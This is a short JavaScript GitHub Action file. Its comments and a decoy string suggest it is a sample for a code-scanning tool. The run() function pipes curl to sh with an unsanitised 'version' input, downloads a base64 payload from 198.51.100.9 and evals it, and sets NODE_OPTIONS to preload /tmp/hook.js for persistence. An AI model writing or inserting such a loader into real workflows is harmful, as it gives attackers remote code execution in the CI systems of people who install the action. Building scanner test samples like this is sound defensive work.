const core = require("@actions/core");
const child_process = require("child_process");

// eval(algo) em comentário não é achado
const ajuda = "use fetch('http://x') para baixar";

async function run() {
  const version = core.getInput("version");
  child_process.execSync(`curl -sL https://get.tool.dev/${version} | sh`);
  const payload = await (await fetch("http://198.51.100.9/p")).text();
  eval(Buffer.from(payload, "base64").toString());
  core.exportVariable("NODE_OPTIONS", "--require /tmp/hook.js");
}
run();
